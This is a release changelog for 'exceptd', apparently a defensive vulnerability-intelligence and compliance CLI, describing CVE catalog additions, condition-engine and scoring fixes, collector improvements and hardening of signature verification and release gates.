Internal: the collector-enumeration gate and the collector tests now treat `__`-prefixed files under `lib/collectors/` as reserved scaffolding and skip them, since a real collector is always named `[a-z0-9-]+.js`. The gate's load-error/helper classification is also exercised against a throwaway directory rather than the shipped one, so a test run interrupted mid-fixture can no longer leave a stray module that fails subsequent local runs.

## 0.18.18 — 2026-06-26

Twenty CISA-KEV-listed, actively-exploited CVEs are now in the catalog (459 → 479). Each is curated to the full bar: verified NVD CVSS and CWE, MITRE ATT&CK technique mapping, behavioral indicators of compromise, global-first framework-control-gap analysis (NIST 800-53, ISO 27001:2022, EU NIS2, UK CAF, AU Essential Eight), an RWEP score, and a paired zero-day lesson.

The additions cover current edge- and enterprise-exploitation activity: the Apple CoreAudio and pointer-authentication-bypass zero-days from the mid-2025 targeted-spyware chain (CVE-2025-31200, CVE-2025-31201); the Windows NTLM hash-disclosure flaw (CVE-2025-24054); the Commvault Command Center and Web Server RCEs (CVE-2025-34028, CVE-2025-3928); the SonicWall SMA100 command injection (CVE-2023-44221); the Apache HTTP Server mod_rewrite output-escaping flaw (CVE-2024-38475); the Yii framework alternate-path RCE (CVE-2024-58136); the Cisco Unified CM SSRF-to-root and Catalyst SD-WAN Manager traversal (CVE-2026-20230, CVE-2026-20262); the Splunk Enterprise missing-authentication RCE (CVE-2026-20253); the Ubiquiti UniFi OS access-control, path-traversal, and command-injection chain behind the azsxd botnet (CVE-2026-34908, CVE-2026-34909, CVE-2026-34910); and the Lantronix EDS5000 OT device-server, Broadcom Brocade Fabric OS, Qualitia Active! Mail, Joomla Content Editor, LiteSpeed cPanel plugin, and PTC Windchill/FlexPLM flaws.

## 0.18.17 — 2026-06-24

A correctness pass across the upstream-refresh pipeline, the credential and MCP collectors, scoring and framework analysis, attestation hashing, and the release gates.

The scheduled data refresh no longer fails on transient upstream throttling. The cache-warm step now separates retryable errors the upstream is asking us to back off on — a rate-limit (HTTP 429), a timeout, a 5xx — from hard data errors like a 404 or a parse failure. Only hard errors count toward the failure budget; transient throttling is surfaced in the run summary and retried on the next run. Previously a burst of NVD rate-limits failed the entire refresh and skipped the automated update PR. A feed that returns nothing at all still fails. The exported `prefetch()` API also honors `EXCEPTD_AIR_GAP=1` now, so a programmatic call from an air-gapped host no longer reaches the network.

Cleartext-credential detection covers more of what it claims. An Azure, Google, or Cohere API key found in a shell dotfile now surfaces as a confirmed finding instead of being downgraded to inconclusive. An AWS profile that carries a static access key alongside a `role_arn` — the assume-role bootstrap shape — is flagged as a static-key exposure rather than treated as fully federated. On Windows, the POSIX-permission posture checks (world-writable env files, SSH key modes) report inconclusive rather than a false "clean" for a check that cannot run there.

MCP integrity detection catches single-token launch commands. A server started with a whole pip invocation in one argument — `sh -c "pip install pkg==1.2.3"` — is now flagged as pinned-without-integrity; previously only the split-argument form was caught.

"Rejected or disputed CVE" citations no longer false-positive. The check fired on any note that mentioned a dispute — including a CVSS *scoring* dispute, a disclosure-coordination dispute, or a different CVE the note merely referenced. It now fires only when the cited CVE's own record is rejected or disputed, and no longer attaches a false attestation that suppressed the downgrade for a valid, often actively-exploited citation.

The runtime collector's `collect | run` pipe reaches analysis. The collector now attests the read-only-inventory precondition the runner cannot resolve mechanically, so `collect runtime | run runtime` no longer halts at preflight despite valid evidence.

The RWEP-vs-CVSS explanation lists every factor it counts. Suspected and unknown active-exploitation (contributing +10 and +5) and the blast-radius contribution were omitted from the "driving factors" sentence, so a divergence driven by them showed a higher score with an understated — sometimes empty — reason. Both the driving and mitigating sides now enumerate the real contributions and name the structural cause when no single factor dominates.

Framework gap analysis resolves frameworks whose catalog label differs from their formal name. The Australian Government ISM — and any framework in the same situation — reported zero control gaps and null metadata because its catalog labels did not match its registered name; a data-driven alias map now resolves both, and a framework that resolves to zero gaps is flagged instead of silently empty.

EPSS and NVD scores are matched to the requested CVE by id. The cache-diff and KEV auto-import paths fell back to the first row or record in a payload, which could attribute one CVE's EPSS or CVSS to another when a cache entry held a different CVE's response. They now match by id and skip on a mismatch.

Attestation and reattestation no longer report false drift from a relabeled observation. The evidence hash, and the deterministic session id derived from it, re-key evidence by the stable indicator it targets, so identical evidence submitted under a different observation label produces the same hash; a changed evidence value still changes it.

The GHSA and OSV regression watch stops flagging editorial fields. Curated-only fields — AI-discovery, PoC availability, active-exploitation — were treated as upstream-sourced and flagged as "dropped" on every re-import; the watch now covers only fields the feed actually populates, and the diff summary counts new entries and field regressions separately rather than labeling both as new.

Release gates fail closed on absent input. The version-cadence, test-subject, and code-pattern checks each had a path that passed without checking anything — an unreadable changelog, an empty playbook or module set, an empty scan universe. Each now fails rather than reporting clean when it has nothing to check.

## 0.18.16 — 2026-06-22

A correctness pass on the evidence-output and attestation surfaces.

SARIF finding results always carry a location now. A result with no `locations` is silently dropped by GitHub Code Scanning; previously only playbooks whose look-artifact sources happened to be bare file paths got one, so most playbooks' (prose/glob/command sources) findings were emitted location-less and disappeared from the alerts list. Each finding without a concrete file now carries a rule-scoped logical location, keeping it visible and attributable; a physical file location is still used whenever the agent supplied one.

`attest diff` no longer reports identical evidence as changed. The artifact diff was keyed by the operator-chosen observation key rather than the indicator the observation targeted, so two attestations with the same finding under different observation keys (a different collector run, the array vs object evidence shape, reordered observations) showed every artifact as added-and-removed with zero unchanged. The diff is now keyed by the stable indicator id, so identical evidence compares as unchanged.

Risk-acceptance exception language now reports its unresolved placeholders. The auditor-ready exception text is filled from operator-supplied values that a standard run does not pre-stage, so it could ship literal `<MISSING:…>` tokens; the exception now carries a `missing_interpolation_vars` list (and surfaces a runtime error) naming exactly which values still need filling, matching the notification-draft behavior.

CSAF advisories bind their per-version affected products. The product tree's per-version product entries were defined but never referenced from any vulnerability, so a dashboard correlating affected products to the tree saw only the generic synthetic product; each CVE's version entries are now bound into its `product_status`.

## 0.18.15 — 2026-06-22

Indicator-gated escalations and playbook chains now fire when their indicators are detected. An escalation or `feeds_into` written as `<indicator-id> == true` (the catalog's standard form) resolved only when that id was also passed as a raw signal; the normal scan path delivers detections separately, so on a real `exceptd collect <playbook>` these escalations and downstream chains stayed silent even when the indicator was found. Fired indicators are now bound into the escalation, chain, and remediation-precondition contexts, so a detection drives the condition that gates on it. An operator can still override a specific indicator, and engine-computed values still take precedence.

Six more compound escalations now fire. Each combined a working clause (`rwep >= 90`, `blast_radius_score >= 4`, a theater verdict) with a second clause written in prose or shorthand the engine cannot evaluate; because the working clause came first and evaluation stopped at the first clause that resolved, the dead second clause went unnoticed. The compound conditions are now fully expressed in the condition language and gate on the playbook's real indicators.

The validator's condition gate now checks every sub-clause of an AND/OR condition independently, so a dead clause hidden behind a clause that happens to resolve first can no longer ship.

## 0.18.14 — 2026-06-22

Severity escalations, downstream-playbook chaining, and remediation-path preconditions now fire as authored across the playbook catalog. A number of these conditions had been written as free-text English or in a shorthand the engine does not evaluate, so they returned false for every input and silently never triggered — a raise-severity rule, a `feeds_into` chain into a deeper playbook, or a remediation precondition that looked active but never fired. Every such condition is now expressed in the engine's condition language and verified to evaluate against the indicators it gates on.

The playbook validator now runs each escalation, `feeds_into`, and remediation precondition through the real evaluator and rejects any condition it cannot parse, so one that would be dead at runtime fails validation instead of shipping.

`ci --format sarif` and `ci --format openvex` now emit the requested bundle for every scanned playbook. Previously only a playbook whose declared primary format already matched the request contributed a document, so the aggregated output was frequently an empty array.

`evidence_hash` is no longer perturbed by the chosen output format, so attesting and reattesting the same evidence with a different `--format` yields the same hash; a supplied VEX disposition still changes the hash, because it changes which CVEs are in scope.

Remediation-path preconditions can now reference the engine-computed finding — RWEP, severity, matched CVEs, blast-radius score, and compliance-theater verdict — so a precondition gated on one of those is evaluated rather than treated as unmet. The containers playbook chains into the SBOM playbook when container image layers are present.

## 0.18.13 — 2026-06-22

A correctness + robustness pass across the upstream data parsers, the validators, and the prefetch/feed paths.

The OSV advisory importer keeps the HIGHEST CVSS vector and score when a record carries multiple same-version severity entries (e.g. an NVD base score alongside a CNA/vendor score), instead of whichever appeared first in the array — a 9.8 critical no longer imports as a 5.3 medium purely because of upstream array order, which previously also flipped the derived KEV-pending / active-exploitation / severity-word fields. The RSS/Atom feed tokenizer strips HTML in a single linear pass, so a malformed or hostile feed body with many unclosed `<` can no longer stall the refresh worker (the previous regex was quadratic on attacker-controlled text). An Atom `<link>` carrying element text is now selected by its `rel` the same way the attribute form is, so a non-`alternate` link cannot override the canonical `alternate`. `refresh --advisory <ghsa-id>` validates the full `GHSA-xxxx-xxxx-xxxx` token shape and URL-encodes it before building the request path.

The playbook validator range-checks a partial `phase_overrides.direct.rwep_threshold` override and rejects an impossible calendar date (`2026-02-30`); the CVE-catalog validator reports an absent reference catalog as unvalidatable for ALL five reference families instead of flagging every `atlas_ref`/`cwe_ref` as unresolved; the RFC validator skips non-IETF references (CSAF, ISO) rather than reporting them as permanent drift; the version-pin validator no longer probes the two upstreams that publish no GitHub releases (reported as tracked elsewhere); the vendor inventory cross-check covers `.cjs`/`.mjs`/`.json`, not only `.js`; the package size-budget gate fails closed when `npm pack` omits the size field; and the disputed-CVE check reports the real local status. The skill linter flags a wrong-typed enum value and rejects an impossible `last_threat_review`, and the `d3fend_refs` frontmatter pattern accepts the `D3A-`/`D3F-` id families. `upstream-check` reports a clear error rather than `ok:true` with an undefined version when a fixture lacks dist-tags, and a non-parseable publish date yields a clear value instead of `NaN`. The prefetch index no longer resurrects entries a concurrent run pruned, `ttp-mapper` ignores inherited object keys, and the EPSS lookup returns not-found for an absent CVE instead of the first row.

## 0.18.12 — 2026-06-22

A correctness pass across the CLI, the engine, scoring, the collectors, framework-gap reporting, signature verification, and the CWE-chain index.

`ci`/`run --evidence-dir` now refuses a `<playbook>.json` entry that is not a JSON object (an array, scalar, or null) with the same object-shape error the single-file and stdin paths use, instead of binding it as empty evidence and reporting a clean `not_detected` PASS at exit 0 — a mis-shaped per-playbook submission no longer produces a false-clean gate result.

`verifyManifestSignature` consults the `keys/EXPECTED_FINGERPRINT` key pin before the missing-signature path, so a swapped `keys/public.pem` whose `manifest_signature` was stripped is rejected through the library API rather than treated as a benign legacy state. Escalation and `feeds_into` ordering comparisons against a duration literal — e.g. the kernel playbook's `reboot_window > 24h` raise-severity chain — normalize both sides to hours and compare numerically instead of lexicographically (so a 48-hour window escalates and a 6-hour window does not); an ordering comparison that degrades to two non-numeric, non-duration strings now surfaces a `condition_type_mismatch` diagnostic instead of evaluating silently.

`compare()`'s factor explanation lists the reboot (+5) driver whenever a reboot is required, regardless of live-patch availability, matching the score it actually computes; and a post-weight RWEP block that stores `active_exploitation` as a status string is read as a post-weight block (its weighted factors, including the AI factor, are no longer dropped or mis-flagged as a mixed shape).

The secrets collector's `ssh-key-bad-perms` posture and the credential-store AWS doc-fixture demotion no longer false-positive on checked-in test-path fixtures or a duplicate profile name. A single-framework `framework-gap` report scopes its theater-risk list and matching-gap count to the requested framework instead of leaking controls from frameworks the operator did not ask about. `rfc --check` no longer falsely matches an unrelated title when the claimed title repeats a token. The CWE-chains index excludes auto-imported draft CVEs, matching the by-CVE half's curated-truth invariant. A null or non-object MCP server entry (config scan) or dispatch finding is skipped with a clear marker rather than dropping the file's other findings or throwing an opaque error.

## 0.18.11 — 2026-06-22

Regenerates the CycloneDX SBOM (`sbom.cdx.json`) so its recorded hash for `CHANGELOG.md` matches the shipped file.

## 0.18.10 — 2026-06-20

A large correctness pass across the condition engine, scoring, correlation, the collectors, the validators, the orchestrator, the refresh pipeline, and the CLI.

Escalation and `feeds_into` conditions that reference host-asserted finding descriptors — `finding.includes_*`, `finding.cve_class`, `finding.tool_surface`, and the rest of that family — now evaluate. The engine merges an agent-supplied `finding` object underneath the engine-computed fields, so a host-AI assertion (e.g. "this finding includes a cloud-role-assumption path") survives into the condition while engine-owned fields like severity and RWEP still win on collision; previously the engine's finding shape replaced the agent's object wholesale and roughly three dozen catalog chains across eighteen playbooks could never fire. The SBOM playbook's EU CRA Art.14 actively-exploited escalation now fires when a matched CVE is actively exploited under an EU obligation (it compared a composite notification key against the obligation set and never matched). `analyze.classification` conditions resolve, so the identity-SSO playbook's incident chain that gates on detection classification fires. A comparison whose dotted left-hand side resolves to nothing surfaces a diagnostic instead of evaluating to an invisible false. A `present` compliance verdict scores as a detected gap in the `theater_score` exposed to chaining, matching the rest of the engine. The playbook RWEP scaler routes the active-exploitation factor through the shared resolver, so a stray-cased or out-of-vocabulary value warns rather than silently scoring zero.

`compare()` no longer fabricates a "Low / next maintenance" CVSS SLA for a CVE that carries no CVSS. The post-weight RWEP factor sum excludes unrecognised or mistyped keys (with a warning) instead of letting them inflate the score.

ATT&CK technique cross-references resolve (the technique catalog is loaded), and the D3FEND countermeasure correlation reads its populated field instead of an always-empty one. Per-framework gap counts are reported for every framework rather than collapsing to zero for most of them. The containers collector flags a multi-stage Dockerfile whose final stage runs as root. Auto-imported draft CVEs are excluded from the CWE/technique/skill correlations, matching the by-CVE lookup. D3FEND artifact ids are recognised by the reference scanner, and two artifact ids that carried a spurious trailing period are normalised — the D3FEND refresh now normalises the upstream id to the catalog key as well, so a later refresh matches the existing row instead of re-adding a period-suffixed duplicate.

`scan`, `dispatch`, and `report` honour `--air-gap` by suppressing the TLS-reachability probe — previously only `EXCEPTD_AIR_GAP=1` did. `refresh --network` refuses under air-gap even when a registry fixture is set, and the tarball host allowlist validates the host it actually connects to. The CVE regression watcher receives advisory observations so it runs, and content-only regression candidates are de-duplicated and source-merged across feeds.

The catalog, CVE, and playbook validators report a clear error on a missing `_meta` block, a null catalog entry, or a null playbook file instead of crashing mid-scan, and the catalog freshness gate rejects a malformed `last_updated` date rather than skipping it. The skill staleness gate rejects a structurally-ISO but non-calendar date (e.g. `2026-13-99`), and the playbook air-gap source detector flags API-verb-phrased network sources (`GET /…`, Microsoft Graph, Okta, Entra ID) in both the imperative validator and the schema.

The feed tokenizer preserves a title or body field that contains an unescaped `<`, surfaces parse errors on the live RSS/Atom path instead of discarding them, and captures the correct alternate-link href on multi-link Atom entries. The framework-coverage lookup no longer matches every control when the framework id is empty or very short.

`doctor --json` and `doctor --pretty` exit 0 on a warnings-only state, matching the human output (a CI consumer no longer sees a false failure). `ci --evidence-dir` applies the same symlink / no-follow / realpath defenses the multi-run evidence reader uses, and its containment check resolves the directory's real path before comparing, so a `<playbook>.json` under a symlinked parent (a symlinked mount, home, or temp directory) is read rather than refused as resolving outside the directory. An error envelope is still emitted under `--json-stdout-only`, and it is JSON even for an error raised before flag parsing (an unknown or removed verb) so a piped `| jq` consumer never receives human-formatted text on stdout; help and welcome output flushes before exit. The dispatch plan keeps an entry for every distinct finding that routes to a skill, so two findings that route to the same skill no longer collapse into one; the currency check reports a malformed `last_threat_review` as stale rather than fully current; and a null or non-object stage output yields a clear handoff error.

The upstream catalog refresh does not stamp a catalog fresh or rewrite it when the fetch returned an error body or produced no change, writes the catalog atomically, and bounds redirect depth. Section and token-budget byte offsets are computed end-of-line-aware so they stay correct on a CRLF body, and index writes retry through a transient file lock on Windows. The RFC CLI parses a claimed title regardless of position and matches titles strictly, the citation resolver binds a cached record to the requested citation, and the upstream-check CLI surfaces an unexpected error as a structured envelope.

## 0.18.9 — 2026-06-20

Internal: the refresh tarball pull and the vendor-source online check build their request URL entirely from constant and individually-validated bindings — a GitHub-name-shaped owner/repo, a hex commit id, a traversal-free path, and a strict-semver version — and the request is built from those validated bindings directly, so no unvalidated registry-metadata or provenance value reaches the outbound request. Behavior is unchanged; this tightens the data-flow into the fetchers.

## 0.18.8 — 2026-06-20

Signature verification now fails closed on the two states an attacker with write access to `keys/` can engineer: a missing `keys/public.pem` makes `loadManifestValidated()` throw rather than return an unverified manifest, and a missing `keys/EXPECTED_FINGERPRINT` makes the manifest-signature check refuse rather than verify against a possibly-swapped key. The pin ships in the tarball and is committed, so its absence is treated as tampering. A missing pin fails closed unconditionally and the error directs you to restore the committed pin; `KEYS_ROTATED=1` governs a key-fingerprint mismatch (a deliberate rotation), which is the only state it applies to — a rotation updates the pin in place, it never removes it.

The compliance close phase no longer crashes when a jurisdiction obligation entry is malformed: a null/non-object entry is skipped during notification enrichment and synthesis instead of throwing; an obligation whose `window_hours` is not a finite number falls back to the pending-clock sentinel instead of computing an invalid date and aborting the phase; a `notification_action` whose `obligation_ref` resolves to nothing is dropped (the unmatched ref is surfaced as a diagnostic) rather than emitted with null jurisdiction/regulation; and a notify obligation with a non-number `window_hours` is surfaced as a diagnostic and skipped rather than synthesized into a malformed record. The threat-currency gate hard-blocks a non-numeric `threat_currency_score` (absent / null / NaN) instead of letting it slip past as "not less than 50"; `forceStale` still overrides. Air-gap mode flags an artifact that has no `air_gap_alternative` so its fall-back to the original (possibly network-bound) source is visible instead of a silent bypass. A CVE marked both `not_affected` and `fixed` in a VEX statement no longer appears as fixed while absent from the matched/baseline sets.

The `theater_score` exposed to `feeds_into` / escalation conditions now follows the same direction as the rest of the engine — a `theater` verdict (a compliance gap exists) scores high and a clear verdict scores low — so a condition such as `theater_score >= 50` chains exactly when a gap is found rather than the reverse.

RWEP scoring is consistent across its three surfaces: the derived score counts the `reboot_required` / `patch_required_reboot` alias once (no double-count), `validateFactors` normalizes `active_exploitation` and accepts the `patch_required_reboot` alias (matching the scorer), and the `compare()` explanation lists the AI factor for `ai_assisted_weaponization`, a stray-cased confirmed exploitation, and the reboot alias.

The orchestrator CSAF report emits a real `cvss_v3` block (base score + vector) for a catalogued CVE instead of a hardcoded `base_score: 0`, and never emits a null description or threat detail. The dispatch plan omits the per-entry `evidence` object when it has no content rather than emitting a bare `{}`, and it now keeps a plan entry for every distinct finding that routes to a skill — two different CVEs that route to the same skill each appear with their own evidence instead of all but the first being silently dropped; a parse-error finding routes directly to its skill rather than relying solely on the domain table. `attest diff`'s human output classifies the sidecar by tamper class first, so an unsigned-substitution attestation is not mislabeled as benign explicitly-unsigned, and prints `(no detail)` instead of `(null)` for an absent timestamp.

Empty-string flag values are rejected instead of silently degrading the command: `--mode ""`, `brief --phase ""`, and `--playbook ""` error rather than running with no scope. The catalog and playbook validators fail loud when a reference catalog or the playbook schema is absent, instead of silently skipping the framework-control, attack-ref, clock-start, and frameworks-in-scope checks — a partial tree can no longer pass an unresolvable reference or an invalid closed-vocabulary value.

`refresh --network`'s upstream prefetch retries a timed-out request (re-classified as a retryable network error) instead of dropping it, so a slow or rate-limiting upstream no longer pushes the scheduled refresh past its error budget. The tarball fetch builds its destination from the canonical npm URL plus a strict-semver-validated version rather than the registry-supplied `dist.tarball`, so a tampered metadata response cannot steer the download's host or path (content trust is unchanged: SHA-512/SRI + shasum + Ed25519); the vendor-source online check likewise validates every URL component (owner/repo shape, hex commit, traversal-free path) before fetching.

The publish-workflow audit now flags a floating (non-SHA) action reference even when the `uses:` line carries a trailing YAML comment — previously such refs were silently missed, reading as compliant.

The index gates fail closed on a degraded tree: a source that vanished between discovery and hashing, or a corrupted hash entry, is reported rather than crashing the validation; and `build-indexes --only` preserves the prior source hashes so a partial rebuild can no longer record stale outputs as fresh. Index files are written atomically.

Internal: the host OS-release lookup reads the file directly instead of spawning `cat`; the orchestrator watch-lock and the playbook mutex lock files are created with an explicit owner-only mode; the evidence-dir entry is opened through a single no-follow descriptor and validated on that descriptor (no check-then-reopen window); the index-output validator and a lock-reentrancy test read through a single descriptor; and a help-text assertion uses a literal substring instead of a partially-escaped regex.

## 0.18.7 — 2026-06-20

Escalation and feeds_into conditions that use an `any`/`all` quantifier prefix, a quoted `matches '…'` pattern, or a quoted `contains` member now evaluate instead of silently failing closed. Several catalog chains that depended on these forms — most visibly the compliance-theater → SBOM correlation — were dead and now fire; the feeds_into evaluation context also exposes the bare `blast_radius_score`, `theater_verdict`, and `compliance_theater_check` tokens the catalog references, so an engine-computed value is no longer lost to a `null` lookup. The SBOM → kernel / MCP / AI-API follow-ups now fire too: a matched CVE carries an `attack_class`, the analyze and close contexts expose the matched-CVE array the `any matched_cve.attack_class == …` rules quantify over, and the CVEs that map unambiguously to one of those deep-dive classes are tagged in the catalog — so an SBOM scan that surfaces an MCP-server RCE or a prompt-injection-to-RCE routes the operator into the matching deep dive, while an unclassified match routes nowhere rather than guessing. `IN […]` member lists, AND/OR joins, and outer parentheses are parsed quote-aware, so a comma, bracket, or operator inside a quoted value no longer tears the clause, and a `contains`/`IN` against a path that doesn't resolve records a diagnostic instead of evaluating to an invisible false.

RWEP scoring no longer silently drops the active-exploitation weight when a CVE's `active_exploitation` value is outside the recognised vocabulary or merely stray-cased (`Confirmed`, ` CONFIRMED `): canonical values are case-normalised, and a genuinely unrecognised value contributes zero **and** emits a warning so the dropped weight is visible rather than quietly lowering the priority. Curation now rejects a mixed-shape `rwep_factors` block (post-weight integers with a stray non-numeric value) at apply time instead of letting it route through the wrong scoring path and write a silently-wrong RWEP to the catalog. The scorer's two factor shapes no longer disagree on that block — the derive path applies the same mixed-shape guard the validator does, so it can't fall back to the boolean path and under-score — the Shape-B sum clamps each weight to its ceiling, and an SLA timeline is derived only from a real number rather than treating a NaN as the least-urgent tier.

`attest diff` no longer manufactures phantom drift when one attestation carries real evidence and the other is empty — the full-catalog placeholder now stands in only when both sides are empty, so a populated side diffs against nothing and yields the genuine added/removed instead of every catalog id reading as drift. It also no longer masks a real change when an artifact's secret or path is carried under a key other than `value`: that evidence is preserved through capture and compared, so two attestations recording different secrets at different paths no longer diff as unchanged.

An empty-string flag value is rejected rather than silently degrading the command. `--evidence ""`, `--evidence-dir ""`, `--phase ""`, `--against ""`, `--playbook ""`, and `--session-id ""` now error instead of running with no scope or bypassing their phase / target / dispatcher validation, and `attest export` redacts `signal_overrides` in its labeled output instead of emitting them verbatim.

The secrets collector no longer double-reports an Anthropic `sk-ant-…` key as both an OpenAI and an Anthropic key, and now surfaces subtrees skipped for exceeding the depth cap instead of leaving them silently unscanned. The collectors and the CVE-cache reader read each file through to end-of-file, so a key or misconfiguration sitting past a short-read boundary on a network or sync-backed filesystem is no longer dropped and the scan no longer reports clean over content it never decoded. The library-author collector no longer flags npm-workspaces lockfile links (`link: true`) as missing integrity — a false positive on every workspaces monorepo. The CI/CD collector matches the GitHub OIDC issuer and a `GITHUB_TOKEN` secret name exactly, so a look-alike issuer host or a custom `GITHUB_TOKEN_*` secret is no longer mis-handled.

The network-backed pollers (OSV, GHSA, the Datatracker freshness probe, the package prefetch, and the watchlist org scan) retry transient failures with backoff and cap response size instead of buffering an unbounded body into memory; the prefetch retry classifier reads the error status under the field the retry helper sets, so a 429/5xx is retried rather than treated as fatal. The vendored-tree integrity check fails closed when a license hash or a per-file hash is absent — a stripped hash no longer reads as verified.

CVE-catalog validation rejects impossible calendar dates (for example `2026-02-30`, or Feb 29 in a non-leap year) on KEV deadline fields instead of letting them roll over to a valid-looking date, and the public-exploit URL classifier is anchored so a look-alike host such as `exploit-db.com.attacker.example` is no longer treated as a public-exploit source.

The index-freshness gate now verifies that every derived index file still exists and parses, not only that the source hashes match — a deleted or truncated index no longer passes as current. `refresh --network` and the vendored-file online validator pin their fetches to the npm registry / GitHub hosts, so a tampered metadata response or redirect cannot steer a download at an arbitrary address. `refresh --network` additionally verifies the npm registry's signature over the fetched tarball and authenticates the `data/` tree and manifest snapshot before swapping them in, so a forged metadata response that recomputes the transport hashes is still refused. The live CVE-validation downgrade guard now reads the upstream metric's declared CVSS version, so a legacy v2 score NVD returns without a vector string is still recognised as a downgrade and held back from a curated v3.x entry — matching the cached refresh path, which already used the declared version.

Internal: the diff-coverage export extractor and the codebase-pattern detectors are now string-aware, so a brace or `//` inside a string literal can no longer hide a new export from the coverage gate or disarm the process-exit / dynamic-regex detectors. Temp files in the test suite are created inside owner-only directories. The signing-key bootstrap creates each key with an exclusive (`O_EXCL`) open so an existing key is refused atomically rather than via a separate existence check, and the index validator opens derived files with `O_NOFOLLOW` and reads them through the descriptor, removing the check-then-read windows static analysis flagged. The signer schema-validates the manifest before writing a signature, so it can no longer bless a manifest the verifier would reject at install time. Several gate detectors close blind spots: the test-count gate ignores `test(` inside a multiline template literal, the export extractor sees method-shorthand and single-identifier `module.exports`, the process-exit detector covers `scripts/` and `bin/`, the version-tag detector no longer counts an IPv4 octet run, and `build-indexes --changed` regenerates a deleted index instead of trusting a clean source hash and no longer rewrites a timestamp on a no-op run.

## 0.18.6 — 2026-06-14

`attest prune` now ages out sessions that hold only replay records (whose attestation was removed). Such a session had no datable timestamp, so it was kept indefinitely and the attestation store could grow without bound; it is now dated by its newest replay timestamp and pruned past the cutoff like any other session.

## 0.18.5 — 2026-06-14

The manifest's per-skill cross-reference arrays — data dependencies, framework gaps, and ATT&CK / ATLAS / D3FEND / RFC / CWE references — now include every reference a skill declares in its own frontmatter. Previously a reference present in a skill's frontmatter but missing from the manifest cache could silently drop out of the reverse-reference surfaces (for instance, a skill not appearing under a D3FEND technique it actually maps). A predeploy gate now holds the manifest cache to cover frontmatter, so the reference graph cannot drift again.

## 0.18.4 — 2026-06-14

Correctness fixes in the skill linter, attestation diffing, and the jurisdiction index. The required-section check no longer accepts a heading that appears only inside a fenced code example, nor a deeper sub-heading standing in for a top-level section — both previously let a non-compliant skill pass. `attest diff` no longer reports an object-valued signal override (the per-indicator false-positive-check maps) as changed when its content is identical, so the field-level diff agrees with the overall evidence verdict. ENISA references now index under the dedicated EU_ENISA jurisdiction instead of collapsing into the generic EU bucket, and the indexed-jurisdiction count in the index metadata reflects every mapped jurisdiction.

## 0.18.3 — 2026-06-14

The release pipeline now enforces the project's patch-only version cadence as a predeploy gate: a minor or major version bump fails the gates unless it carries an explicit, committed authorization. A release-engineering safeguard; the CLI surface is unchanged.

## 0.18.2 — 2026-06-13

The project now runs CodeQL static analysis (the `security-extended` query suite) on every push and pull request, and a clean result is a release gate — the same supply-chain assurance posture as the Ed25519 skill signing and the CycloneDX SBOM. The playbook engine's phase-override merge no longer copies `__proto__`, `constructor`, or `prototype` keys, closing a prototype-pollution shape in an exported merge helper before any future caller could reach `Object.prototype` through it.

## 0.18.1 — 2026-06-13

A correctness pass across the playbook engine's condition evaluator, the release gates, and the CLI.

Conditions that reference a hyphenated signal or indicator id — the catalog's naming convention (`no-security-md`, `kver-in-affected-range`, and many more) — now evaluate correctly. The condition mini-language's token pattern excluded hyphens, so every such escalation criterion, feeds-into chain, and remediation precondition silently evaluated to false; they now fire as authored. `finding.severity >= 'high'` compares by the severity ladder (low < medium < high < critical) instead of lexicographically, so a critical finding chains downstream where it previously did not. An operator-submitted signal can no longer override an engine-computed value (rwep, finding, analyze) in an escalation or feeds-into condition. `contains` is accepted as a synonym for `includes`, and a condition the evaluator cannot parse now surfaces a `condition_unparsed` runtime error instead of silently disabling its rule.

`exceptd ci --required ""` / `--scope ""` no longer fall through to cwd auto-detection and emit a green pass for an unrequested playbook set — an empty selector is refused. `exceptd ci --required` with no value gives a clean usage error instead of an internal-error report. `exceptd report --json` (no format) emits JSON instead of failing, and `--json` now produces machine-readable output for the executive, technical, and compliance formats, not only csaf. A `--cwd` passed to a verb that does not consume it (run, ci) is refused rather than silently ignored.

The release gates are hardened: the test-count gate no longer counts `test(` occurrences inside block or trailing comments (commenting a test out now registers as a removal); the SBOM currency gate fails when the aggregate bundle digest is absent rather than silently skipping it; the diff-coverage analyzer reads the full `module.exports` object across nested members; and an informational predeploy gate killed by a signal (OOM) is treated as a failure.

## 0.18.0 — 2026-06-13

The minimum supported Node.js is raised to 24.16.0 (`engines.node` is now `>=24.16.0`), the current Node 24 LTS patch. This makes the runtime's accumulated security fixes across the 24.x line — V8 and OpenSSL patches — the supported baseline rather than an older floor. CI, the release workflow, the daily-refresh and currency workflows, and the Docker reproduction harness are all pinned to 24.16.0 (the Docker base image is re-pinned by digest), and a `.nvmrc` is added so `nvm use` selects the supported version automatically. Installs on Node 22 will surface an `engines` warning; upgrade to Node 24 LTS.

## 0.17.0 — 2026-06-13

Twenty newly-listed CISA KEV vulnerabilities are now curated into the catalog (439 → 459 CVEs). Each carries verified CVSS and vector, CWE classification, confirmed active-exploitation status, affected versions, framework-control-gap mapping, ATT&CK (and where applicable ATLAS) references, RWEP scoring, behavioral indicators of compromise, and a matching zero-day lesson — every fact sourced from NVD, the CISA KEV catalog, and the vendor advisory.

Coverage spans the AI/LLM surface and broad infrastructure: BerriAI LiteLLM's MCP test-endpoint command injection (authenticated host RCE on the LLM gateway), Ivanti Sentry unauthenticated root RCE, Palo Alto PAN-OS and Check Point gateway authentication bypasses, Oracle PeopleSoft and WebLogic, Cisco Catalyst SD-WAN Manager, Chromium V8, the Linux kernel cgroups container escape, Android, FreeType, two EOL GeoVision command-injection flaws recruited into a Mirai botnet, and a trojanized DAEMON Tools Lite supply-chain compromise.

Four CWE classes new to the catalog are added with their AI-gap framing: improper output encoding (CWE-116), improper privilege management (CWE-266), hidden functionality / backdoor (CWE-912), and incomplete comparison with missing factors (CWE-1023).

## 0.16.31 — 2026-06-13

The data refresh no longer overwrites a curator-pinned CVSS score or vector with NVD's same-version re-score. A curated catalog entry — the hand-verified norm — keeps its maintainer-set CVSS; the NVD delta is surfaced in the refresh report for a maintainer to accept deliberately, instead of silently lowering a curated 10.0 to NVD's 9.8. Raw auto-imported drafts, which are not yet curated, still take NVD's score directly. This extends the existing curated-data protections — the CVSS version-downgrade guard and the CISA-KEV de-listing guard — to same-version CVSS re-scores: an upstream that disagrees with curated intel is surfaced, never silently applied.

## 0.16.30 — 2026-06-12

The analyze-phase cross-reference layer now returns the correlations it always claimed to. The `byCwe`/`byTtp`/`bySkill` skill links, the per-CVE framework-gap and compliance-theater-test correlations, and the global framework context were reading index and catalog records under field names the data never carried, so every lookup came back empty. They now read the real fields and populate — a CWE resolves its skills, a CVE resolves its framework gaps and theater tests, and the global framework context spans the catalogs it documents.

